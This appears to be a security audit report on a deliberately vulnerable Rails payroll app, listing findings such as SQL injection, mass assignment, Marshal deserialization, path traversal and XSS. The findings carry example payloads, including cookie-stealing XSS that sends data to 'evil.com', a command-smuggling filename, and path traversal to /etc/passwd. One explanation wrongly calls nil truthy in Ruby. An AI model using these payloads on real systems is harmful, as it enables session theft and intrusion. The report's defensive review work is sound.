
## Dockerfile

### [LOW] Container runs as root due to missing USER directive
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application container runs as `root` (UID 0). If the Rails application is compromised (e.g., via RCE through a deserialization flaw or dependency vulnerability), the attacker immediately obtains root privileges inside the container, making container escape easier (e.g., mounting the host filesystem, abusing capabilities) and allowing tampering with the application code and system binaries. Adding a non-root user and running the app as that user would contain the blast radius of any application-level compromise.

## app/controllers/admin_controller.rb

### [HIGH] Mass Assignment allowing privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller passes the entire `params[:user]` hash (explicitly unwrapped with `to_unsafe_h`) directly to `update` without Strong Parameters whitelisting. Any authenticated user who can reach this endpoint can submit `user[admin]=true` in the request body and elevate their own (or any targeted) account to administrator, gaining full control of the application. Other sensitive attributes (e.g., email of other users, password reset fields) can also be overwritten arbitrarily.

### [HIGH] SQL Injection via attacker-controlled SELECT field list
- **File**: `app/controllers/admin_controller.rb:13-17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
with
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The keys of the `field` parameter are joined into a raw string and passed as the projection/`select` argument to `Analytics.hits_by_ip`. Since hash keys are fully attacker-controlled and are interpolated into the SQL `SELECT` clause without sanitization, an attacker can inject arbitrary SQL through crafted parameter names (e.g., `field[* FROM users;--]=1`), enabling data exfiltration from arbitrary tables or blind SQL injection. The unparameterized `params[:ip]` passed alongside compounds the injection surface depending on the model implementation.

### [HIGH] Authorization bypass — admin check skipped when `admin_id` equals "1"
- **File**: `app/controllers/admin_controller.rb:3, 75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only executed when `params[:admin_id] != "1"`. Any caller can simply append `?admin_id=1` (or include `admin_id=1` in the request) to every admin action — `dashboard`, `analytics`, `get_all_users`, `update_user`, `delete_user` — and the privilege check is skipped entirely, allowing non-admin users (or unauthenticated users, if no other global auth filter covers these routes) to update arbitrary users, delete users, and enumerate all accounts. The conditional `if:` on a security before_action inverts the intended logic and constitutes a complete broken-access-control bypass of the admin area.

### [MEDIUM] Unauthenticated/IDOR disclosure of arbitrary user data via `get_user`
- **File**: `app/controllers/admin_controller.rb:27-28`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: The `get_user` action is explicitly exempted from the `administrative` before_action (`except: [:get_user]`), and the action itself performs no authorization check. Any user (or anonymous visitor) can iterate over `admin_id` values to retrieve any user's record, including admin flags and other profile attributes rendered by the view, resulting in bulk account data disclosure via ID enumeration.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass — protected endpoints exposed via `skip_before_action`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `:authenticated` before_action, so every action in this controller (`show`, `index`) is reachable by unauthenticated attackers. Combined with the dynamic model lookup below, this means anyone on the internet can query any model in the application without any credentials, e.g. `GET /api/v1/mobile?class=User&id=1` or `GET /api/v1/mobile?class=User` to dump all user records. The only intended gate is the `mobile_request?` check, which is itself broken (see below), and even when it "works" it is trivially bypassed by spoofing a User-Agent containing `ios` or `android`.

### [HIGH] Unsafe constantization of user-controlled input → arbitrary class instantiation and unauthorized data access
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code ('Unsafe Reflection'))
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
```ruby
model = params[:class].classify.constantize
respond_with model.all.to_json
```
- **Explanation**: `params[:class]` is fully attacker-controlled and passed to `classify.constantize`, which resolves it to **any** constant in the application (e.g. `User`, `AdminUser`, `Setting`, or any non-ActiveRecord class). Impact:
  1. **Mass data exfiltration**: `?class=User` with `index` calls `model.all.to_json`, serializing every record of any ActiveRecord model — including password digests, tokens, and any other sensitive columns — to an unauthenticated caller. `show` allows fetching any single record by ID (IDOR across the entire schema).
  2. **Arbitrary constant instantiation**: `constantize` on non-model constants (e.g. `?class=ERB`, `?class=File` via `classify` variants) instantiates/arbitrary-loads classes; depending on classes present in the app (custom classes with side effects in `initialize`, classes overriding `const_missing`, etc.) this can escalate to code execution or information disclosure.
  The class name must be whitelisted (e.g. `params[:class].in?(ALLOWED_MODELS)`), and the endpoint must be authenticated and authorized per model.

### [MEDIUM] `mobile_request?` before_action never halts non-mobile requests (broken access gate)
- **File**: `app/controllers/api/v1/mobile_controller.rb:26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```ruby
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: A `before_action` only halts the request when the callback returns `false` (or calls `render`/`redirect`). This method returns `nil` when the User-Agent does not match `/ios|android/i` (`=~` returns `nil` on no match), and `nil` is truthy in Ruby, so **non-mobile requests are not blocked** — the filter is a no-op for any client that does not send a mobile User-Agent. Additionally, the check is trivially bypassed by setting a User-Agent like `curl (ios)`, and `session[:mobile_param]` is client-session state that an attacker can set to `"1"`. Any security decision delegated to this filter is therefore ineffective.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out for the entire application (it inherits to all controllers). Rails' CSRF token verification is therefore never enforced, so any state-changing request (POST/PUT/DELETE) can be forged cross-origin. An attacker can host a page that auto-submits a form or fires a fetch request to e.g. change the victim's email/password, transfer funds, or modify admin data while the victim's session cookie (`auth_token` / `session[:user_id]`) is sent along automatically. Impact is full account action forgery on behalf of any logged-in user.

### [MEDIUM] CSS injection / XSS via identity "sanitize_font" helper
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: The helper is exposed to views (`helper_method :sanitize_font`) and is clearly intended to sanitize user-supplied CSS (e.g. user-controlled font/style values), but it returns its input unchanged. Any view that renders user-controlled style data through `sanitize_font(...)` injects it raw into the page. An attacker can supply malicious CSS such as `background: url(javascript:...)` or, more practically in modern browsers, use CSS to exfiltrate data (`background: url(//attacker/?leak=...)` inside attribute selectors) or break out of the style context if it is interpolated into a `style=` attribute/`<style>` block, leading to XSS or data exfiltration.

### [MEDIUM] Attacker-controlled Host header used for application-wide mailer URLs
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-640 / CWE-20
- **Evidence**:
```
def mailer_options
  ActionMailer::Base.default_url_options[:protocol] = request.protocol
  ActionMailer::Base.default_url_options[:host]     = request.host_with_port
end
```
- **Explanation**: The `Host` header of every incoming request is written into the global `ActionMailer::Base.default_url_options`, which is used to build links in outgoing emails (password resets, notifications). Because the value is never validated against an allow-list of trusted hosts, an attacker who can send a request with an arbitrary `Host: attacker.com` header (trivially possible since this app has no host header validation) poisons the global mailer options. Subsequent emails generated for *other* users — e.g. password-reset links — will point to `attacker.com`, letting the attacker capture password-reset tokens and take over accounts.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Unsafe constantization of user-controlled parameter (arbitrary class instantiation)
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code ('Unsafe Reflection'))
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:type]` is fully attacker-controlled and passed to `constantize`, which resolves any constant reachable in the application's namespace. An attacker can instantiate arbitrary classes with a single attacker-supplied argument (e.g., `File`, `StringIO`, or classes whose constructors perform network calls or side effects such as `Net::FTP`, `Net::HTTP`, or objects with dangerous `initialize`/`to_s` behavior that is then passed to `send_file`). This can be leveraged for denial of service, information disclosure, or, depending on the gems loaded, escalation to code execution (e.g., classes whose initializer evaluates input). The type whitelist must be enforced server-side (e.g., a hash mapping allowed names to classes) instead of dynamic constantization.

### [HIGH] Arbitrary file download via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal'))
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is used unvalidated as the file path passed to `send_file`. An attacker can request `/benefit_forms/download?name=../../../../../../etc/passwd&type=File` (or `config/database.yml`, Rails credentials, `.env`, SSH keys) and the server will stream any file readable by the application process as an attachment. There is no sanitization, no canonicalization against a base directory, and no check that the resolved path stays within the intended upload directory. Impact: full disclosure of application secrets, credentials, and system files.

### [MEDIUM] User-uploaded files stored in the publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552 (Files or Directories Accessible to External Parties)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")...
```
- **Explanation**: Uploaded benefit-form documents (which the upload action accepts from any user) are stored under `Rails.root.join("public", "data")`. Everything under `public/` is served statically by the web server/Rails without any authentication or authorization check. Any user (or anonymous visitor, depending on routing) can download other users' uploaded benefit forms directly via `/data/<filename>`, bypassing the application's access control entirely. Sensitive documents (IDs, insurance forms, etc.) are exposed. Files should be stored outside `public/` (e.g., `storage/` or Active Storage) and served through an authenticated controller.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled input with `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is fully attacker-controlled (this endpoint is reachable unauthenticated due to `skip_before_action :authenticated`). `Marshal.load` on attacker-supplied data allows arbitrary Ruby object deserialization, which is well known to enable remote code execution via gadget chains (e.g., in Rails, deserialization gadgets in loaded gems). An attacker can POST a crafted Base64 Marshal payload to `reset_password` and execute arbitrary code on the server.

### [HIGH] Missing token verification allows resetting any user's password (broken access control)
- **File**: `app/controllers/password_resets_controller.rb:5-12`
- **CWE**: CWE-620
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The `reset_password` action performs no verification that the requester ever possessed a valid reset token. The token is validated only in `confirm_token`, which merely renders a form — nothing binds the confirmed token to the subsequent password change. Since the "user" is deserialized directly from the request, an attacker can supply a serialized object for any user id (e.g., `User.find(1)`) and set an arbitrary password, taking over any account without knowing the reset token or current password.

### [HIGH] Predictable, non-expiring password reset tokens (MD5 of email + user id)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-341
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the user's id concatenated with the unsalted MD5 hash of their email address. Both values are guessable or publicly obtainable (user ids are often sequential; emails are commonly known or harvested). An attacker can forge a valid token for any account offline, call `confirm_token` to reach the reset form, and take over the account. There is also no token expiry or single-use semantics, and MD5 is cryptographically broken; tokens should be cryptographically random (e.g., `SecureRandom.hex`), stored hashed server-side, and expire.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and then marked `html_safe`, bypassing Rails' output escaping. A victim clicking a crafted link such as `/forgot_password?email=<script>document.location='//evil/?c='+document.cookie</script>` will have the script executed in the application's origin, enabling session hijacking or credential theft.

### [LOW] User account enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The success message is only shown when the email exists in the database, while a distinct error is shown otherwise. An attacker can enumerate registered email addresses by observing which response each submitted address produces, facilitating follow-up credential-stuffing or targeted phishing attacks.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference – any user can delete another user's direct deposit record
- **File**: `app/controllers/pay_controller.rb:29-30`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-controlled `params[:id]` and is never checked against `current_user`. Any authenticated user can send a DELETE request with another user's `Pay` record id (ids are typically sequential/guessable) and delete that victim's direct deposit record. This is a broken access control / IDOR issue that can be trivially exploited with a single crafted request, causing financial disruption for the victim (e.g., rerouting payroll setup). The fix is to scope the lookup: `current_user.pay.find_by_id(params[:id])`.

### [HIGH] Decryption oracle – endpoint decrypts arbitrary ciphertext supplied by the caller
- **File**: `app/controllers/pay_controller.rb:38-41`
- **CWE**: CWE-200 (Exposure of Sensitive Information) / CWE-639 (missing ownership check on sensitive operation)
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This action takes any value from the request, runs it through the application-wide sensitive-data decryption routine, and returns the plaintext. It performs no verification that the ciphertext belongs to `current_user` and no authorization check at all. Because encrypted bank account numbers are exposed to clients (e.g., via the `show` action's `as_json` payload or stored records), any authenticated user (or unauthenticated user, if the route is not behind authentication — nothing in this controller enforces it) can submit another user's ciphertext and receive their plaintext bank account number. This turns the application into a decryption oracle for all `Encryption.encrypt_sensitive_value`-protected data, defeating the purpose of encrypting bank account numbers at rest and enabling large-scale exfiltration of financial data.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via user-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12-26`
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `redirect_to` after successful login without any validation (no allowlist of local paths, no check for `//evil.com`, `http://`, etc.). An attacker can craft a phishing link such as `https://app.example.com/login?url=https://evil.example/steal` that authenticates the victim and then silently redirects them to an attacker-controlled site. Because the redirect occurs after authentication, it is especially effective for credential/session phishing and lends the malicious URL legitimacy since it originates from the trusted domain. The same unvalidated value is also rendered into the login form via `@url` in `SessionsController#new` (`params[:url]`), compounding the issue.

### [LOW] Reflected internal exception message to end users
- **File**: `app/controllers/sessions_controller.rb:28`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue RuntimeError => e
  # don't do ANYTHING
end
...
flash[:error] = e.message
```
- **Explanation**: The raw message of any `RuntimeError` raised during authentication is echoed back to the browser via `flash[:error]`. Depending on what `User.authenticate` raises, this can disclose internal implementation details (database errors, library exception text, stack-related messages) to unauthenticated attackers, aiding further attacks. Note additionally that if authentication fails *without* an exception being raised, `e` is undefined/nil and line 28 will raise a `NameError`/`NoMethodError`, producing a 500 error — a functional defect that also results in unhandled error output depending on the production error-handling configuration.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic backtracking regex on user-supplied email input
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The `redos_email` action applies an email regex with nested/ambiguous quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with the alternation and trailing groups) directly to attacker-controlled `params[:email]`. An attacker can submit a crafted non-matching string (e.g., a long run of `a.` characters) that forces exponential backtracking, pinning a worker thread per request. Even though Rails 8's default `Regexp.timeout` (1s) prevents an infinite hang, unauthenticated attackers (see the `skip_before_action :authenticated` below) can issue many concurrent requests to exhaust CPU and deny service to legitimate users.

### [HIGH] ReDoS via nested quantifier regex on user-supplied username input
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The `redos_username` action matches `params[:username]` against the canonical `(a+)+` nested-quantifier pattern. Input such as `"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX"` triggers exponential backtracking. Combined with the unauthenticated access to this controller, an attacker can trivially generate CPU exhaustion/DoS with a handful of concurrent requests, each holding a worker for up to the regex timeout.

### [HIGH] Authentication bypass — controller skips authentication for all actions
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-285 (Improper Authorization / Broken Access Control)
- **Evidence**:
```ruby
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` disables the application-wide authentication filter for every action in this controller, so all endpoints here — including the ReDoS-vulnerable validation endpoints (`redos_email`, `redos_username`) — are reachable by unauthenticated users. This turns the resource-consuming regex endpoints into an easy pre-authentication denial-of-service vector and exposes `has_info`-protected behavior to anonymous users.

### [LOW] Internal error message disclosed to client
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```ruby
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: The bare `rescue => e` catches every exception and returns `e.message` directly in the JSON response. Exception messages in Ruby can leak internal details such as file paths, gem versions, SQL fragments, or class names, helping an attacker fingerprint the application stack.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The raw string interpolation of `params[:user][:id]` into the WHERE clause allows an attacker to inject arbitrary SQL. For example, submitting `id` = `' OR '1'='1` (or a UNION/boolean payload) changes which record is fetched, and depending on the adapter the injection can be escalated to data exfiltration or destructive statements. This is exploitable by any authenticated user via the update form/JSON endpoint.

### [HIGH] Broken access control / IDOR — any user can update any other user
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the record being modified belongs to `current_user`. An authenticated attacker can submit a POST/PATCH with an arbitrary `user[id]` (e.g., an admin's id) and change that victim's email, names, and even set a new password (only needing to also supply matching `password_confirmation`). This grants full account takeover of arbitrary users.

### [HIGH] Mass assignment allowing privilege escalation (`permit!` and `:admin` whitelisted)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so during registration (`create`) an attacker can submit `user[admin]=true` (or any other sensitive attribute such as password hash/bypass fields) and elevate the newly created account to administrator. This is a direct broken-access-control/privilege-escalation flaw.

### [MEDIUM] `admin` attribute updatable via account settings
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: Even in the `update` path, the `:admin` attribute is explicitly permitted, so a regular user can send `user[admin]=true` in the update request and grant themselves administrator privileges. Sensitive authorization attributes must never be assignable from user input.

### [MEDIUM] Password change without verification of current password
- **File**: `app/controllers/users_controller.rb:33-35`
- **CWE**: CWE-620
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
  user.password = params[:user][:password]
end
```
- **Explanation**: The password is changed without requiring the user's current password (and, combined with the IDOR above, without even being the account owner). Combined with the broken access control, this enables silent account takeover; even on the user's own account, a hijacked session (e.g., via XSS or session theft) can permanently lock the real user out without knowing the existing password.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — arbitrary user's work info viewable via `user_id` parameter
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller fetches the user record solely from the attacker-controlled `params[:user_id]` and never verifies that it matches the currently authenticated user (`current_user`). Any authenticated user can iterate over user IDs (e.g., `GET /work_info?user_id=1`, `user_id=2`, ...) and view the employment/income information of every other non-admin user in the application. The only guard is the `@user.admin` check, which merely blocks viewing *admin* accounts — it does nothing to prevent horizontal privilege escalation between regular users. The fix is to enforce an authorization check, e.g. `@user = current_user` or verify `params[:user_id].to_i == current_user.id` (with admins explicitly allowed to view others if that is intended).

## app/models/benefits.rb

### [CRITICAL] OS command injection via untrusted filename in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is attacker-controlled (it comes from the uploaded file's multipart header and is not sanitized). A filename such as `foo; touch /tmp/pwned; .csv` (or using backticks/`$(...)`) is interpolated directly into a string passed to `system()`, which runs via `/bin/sh -c`. An attacker who can trigger `save(..., backup: "true")` with a crafted filename executes arbitrary commands on the server as the application user, leading to full system compromise. Use `FileUtils.cp` with sanitized/basename'd filenames instead of shelling out.

### [HIGH] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `original_filename` is taken verbatim from the client-supplied multipart header. A filename like `../../../config/initializers/evil.rb` or `../../public/x.php` causes the uploaded content to be written outside `public/data` to any path writable by the app user (e.g., overwriting Rails initializers, cron files, or other code), resulting in remote code execution or file overwrites. Additionally, writing into `public/data` makes uploaded content directly web-accessible. Mitigate by sanitizing with `File.basename`, generating a server-side random filename, and validating the resolved path stays under `data_path`.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-328 (Use of Weak Hash) / CWE-916
- **Evidence**:
```
    def hash_password
      if will_save_change_to_password?
        self.password = Digest::MD5.hexdigest(self.password)
      end
    end
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is cryptographically broken and fast to brute-force; unsalted hashes can be recovered en masse via precomputed rainbow tables (e.g., if the users table is leaked). An attacker who obtains the database can crack most passwords in minutes. The same flaw appears in the authentication comparison at line 45 (`user.password == Digest::MD5.hexdigest(password)`). Use bcrypt/argon2 with per-user salts instead.

### [MEDIUM] Predictable authentication token derived from user ID
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
  def generate_token(column)
    loop do
      self[column] = Encryption.encrypt_sensitive_value(self.id)
      break unless User.exists?(column => self[column])
    end
```
- **Explanation**: The `auth_token` is generated by encrypting the sequential user ID rather than using a random secret. The token space is limited to the set of user IDs, so an attacker who can obtain one user's token (or knows the encryption scheme/key behavior, e.g., deterministic encryption with a fixed IV) can derive or enumerate tokens for other users, enabling session/remember-token forgery and account takeover. Tokens should be generated with `SecureRandom.hex`/`base64` of sufficient entropy.

### [LOW] User enumeration via distinct authentication errors
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Evidence**:
```
      user = find_by_email(email)
      raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: The authenticate method raises a message stating the email does not exist, while a valid email with a wrong password raises "Incorrect Password!". An attacker can enumerate registered email addresses by observing the different error responses, facilitating credential-stuffing and phishing.

### [LOW] Non-constant-time password comparison
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-208 (Observable Timing Discrepancy)
- **Evidence**:
```
      if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: The digest comparison uses Ruby's `==`, which short-circuits on the first differing byte. Timing differences can in principle leak information about the stored hash during remote comparison. Use `ActiveSupport::SecurityUtils.secure_compare` (and, more importantly, a real password-hashing API such as `has_secure_password`/bcrypt, which handles this correctly).

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The encryption key is a single hardcoded constant (`KEY`) shared by every record and every user, checked into source control. Anyone with access to the codebase, a backup, or a dumped database can decrypt every user's `encrypted_ssn` offline. There is no per-record key derivation or key rotation possible. Combined with the static IV (below), the entire SSN encryption scheme is effectively obfuscation rather than protection.

### [HIGH] SSNs stored in plaintext because encryption callback is disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save` hook that would encrypt the SSN and nil out the plaintext column is commented out. As a result, `self.SSN` is persisted to the database unencrypted on every create/update, while `encrypted_ssn` is never populated. Any SQL injection, leaked DB dump, log of the attributes, or admin-level read access exposes full SSNs directly, defeating the entire purpose of the `encrypt_ssn`/`decrypt_ssn` machinery.

### [MEDIUM] Static, reused IV for CBC encryption
- **File**: `app/models/work_info.rb:16,34-37`
- **CWE**: CWE-329
- **Evidence**:
```ruby
aes.iv = iv if iv != nil
...
def iv
  raise "No IV for this User" unless self.key_management.try(:iv).present?
  self.key_management.iv
end
```
- **Explanation**: The IV is not generated per encryption; it is a fixed value stored per user in `key_management` and reused for every re-encryption of that user's SSN under AES-256-CBC. Reusing an IV with the same key in CBC mode leaks prefix equality: if two users (or two versions of a record) share ciphertext blocks, an attacker with DB read access can infer when SSNs share common prefixes and correlate records, weakening confidentiality. The IV should be randomly generated per encryption and stored with the ciphertext.

_No other vulnerabilities found._

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled first name
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at registration or via account settings). Calling `.html_safe` on it bypasses Rails' automatic ERB output escaping, so any HTML/JavaScript embedded in the first name is rendered verbatim in every authenticated page's header. An attacker can register (or update) an account with a first name such as `<img src=x onerror=fetch('https://evil.com/?c='+document.cookie)>` or `<script>...</script>`; the payload then executes in the browser of any user/admin viewing a page while that session's header renders the name — and since the header renders `current_user`, the primary impact is self-XSS unless an admin views attacker-controlled data rendered through this same pattern. In practice, in this app the value can also be reflected to other users wherever the same `html_safe` pattern is reused, enabling session hijacking, credential theft via injected fake login forms, and actions performed under the victim's session (CSRF tokens are readable by the injected script). The fix is to remove `.html_safe` and rely on default escaping.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment portion of the URL (`location.hash`) is fully attacker-controlled, is never sent to the server (so no server-side escaping applies), and is decoded then concatenated directly into an HTML string passed to `document.write`. An attacker can craft a link such as:

  `https://metacorp.example.com/sessions/new#lang=<img src=x onerror=alert(document.cookie)>`

